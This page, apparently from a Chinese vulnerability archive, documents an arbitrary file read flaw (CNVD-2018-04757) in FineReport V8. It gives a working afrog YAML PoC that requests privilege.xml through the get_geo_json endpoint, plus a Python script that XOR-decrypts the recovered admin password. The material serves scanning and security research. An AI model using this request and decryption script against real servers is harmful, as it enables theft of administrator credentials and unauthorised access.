---
title: 'CNVD-2018-04757: 帆软报表 V8 get_geo_json 任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: 帆软
product: 帆软FineReport报表
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2018/CNVD-2018-04757.yaml
biupoc_url: https://poc.biu.life/ti/2JdwOYHC3RZ4soeYxFssARIWAbYgobznzS2B3muEp-o0YFZH-PBQ-w8v9SHOOf6qHPtHVgCWtJ5Coiralm7x5MZn8iQXnzSxYVYpj2d6wC4jVM2jP2ks0p0sz1__FWhbfg
references:
- https://github.com/tzwlhack/Vulnerability/blob/main/%E5%B8%86%E8%BD%AF%E6%8A%A5%E8%A1%A8%20v8.0%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E%20CNVD-2018-04757.md
- https://blog.csdn.net/banana/article/details/154470127
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E5%B8%86%E8%BD%AF%E6%8A%A5%E8%A1%A8-V8-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E-CNVD-2018-04757.md
- https://blog.csdn.net/huangyongkang666/article/details/128762993
- https://cn-sec.com/archives/297038.html
- https://blog.csdn.net/jj890/article/details/150407095
- https://www.saury.net/poc-navigation
- https://blog.csdn.net/weixin_42525551/article/details/160103627
---

# CNVD-2018-04757: 帆软报表 V8 get_geo_json 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/2JdwOYHC3RZ4soeYxFssARIWAbYgobznzS2B3muEp-o0YFZH-PBQ-w8v9SHOOf6qHPtHVgCWtJ5Coiralm7x5MZn8iQXnzSxYVYpj2d6wC4jVM2jP2ks0p0sz1__FWhbfg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：帆软FineReport报表
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

FineReport报表软件是一款纯Java编写的，集数据展示(报表)和数据录入(表单)功能于一身的企业级web报表工具。FineReport v8.0版本存在任意文件读取漏洞，攻击者可利用漏洞读取网站任意文件使用如下解密脚本可解密得到密码```cipher = '___0072002a00670066000a' #密文PASSWORD_MASK_ARRAY = [19, 78, 10, 15, 100, 213, 43, 23] #掩码Password = ""cipher = cipher[3:] #截断三位后for i in range(int(len(cipher) / 4)):c1 = int("0x" + cipher[i * 4:(i + 1) * 4], 16)c2 = c1 ^ PASSWORD_MASK_ARRAY[i % 8]Password = Password + chr(c2)print (Password)```body="isSupportForgetPwd"

## PoC

```yaml
id: CNVD-2018-04757

info:
  name: 帆软报表 V8 get_geo_json 任意文件读取漏洞
  author: zan8in
  severity: critical
  verified: true
  description: |
    FineReport报表软件是一款纯Java编写的，集数据展示(报表)和数据录入(表单)功能于一身的企业级web报表工具。
    FineReport v8.0版本存在任意文件读取漏洞，攻击者可利用漏洞读取网站任意文件
    使用如下解密脚本可解密得到密码
    ```
      cipher = '___0072002a00670066000a' #密文
      PASSWORD_MASK_ARRAY = [19, 78, 10, 15, 100, 213, 43, 23] #掩码
      Password = ""
      cipher = cipher[3:] #截断三位后
      for i in range(int(len(cipher) / 4)):
          c1 = int("0x" + cipher[i * 4:(i + 1) * 4], 16)
          c2 = c1 ^ PASSWORD_MASK_ARRAY[i % 8]
          Password = Password + chr(c2)
      print (Password)
    ```
    body="isSupportForgetPwd"
  reference:
    - https://mp.weixin.qq.com/s/339OfovdxZ98HHBXFnjOFQ
  tags: cnvd,cnvd2018,lfi,帆软,report,fineReport,fileread
  created: 2020/09/11

rules:
  r0:
    request:
      method: GET
      path: /WebReport/ReportServer?op=chart&cmd=get_geo_json&resourcepath=privilege.xml
    expression: response.status == 200 && response.body.bcontains(b'<![CDATA[admin]]') && response.body.bcontains(b'op=fr_platform]]>') && response.body.bcontains(b'PrivilegeManager')
  r1:
    request:
      method: GET
      path: /report/ReportServer?op=chart&cmd=get_geo_json&resourcepath=privilege.xml
    expression: response.status == 200 && response.body.bcontains(b'<![CDATA[admin]]') && response.body.bcontains(b'op=fr_platform]]>') && response.body.bcontains(b'PrivilegeManager')
expression: r0() || r1()
```

独立文件：[`pocs/2025/2025_cnvd-2018-04757-帆软报表-v8-get-geo-json-任意文件读取漏洞.yaml`](../../pocs/2025/2025_cnvd-2018-04757-帆软报表-v8-get-geo-json-任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2018/CNVD-2018-04757.yaml
- https://github.com/tzwlhack/Vulnerability/blob/main/%E5%B8%86%E8%BD%AF%E6%8A%A5%E8%A1%A8%20v8.0%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E%20CNVD-2018-04757.md
- https://blog.csdn.net/banana/article/details/154470127
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E5%B8%86%E8%BD%AF%E6%8A%A5%E8%A1%A8-V8-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E-CNVD-2018-04757.md
- https://blog.csdn.net/huangyongkang666/article/details/128762993
- https://cn-sec.com/archives/297038.html
- https://blog.csdn.net/jj890/article/details/150407095
- https://www.saury.net/poc-navigation
- https://blog.csdn.net/weixin_42525551/article/details/160103627
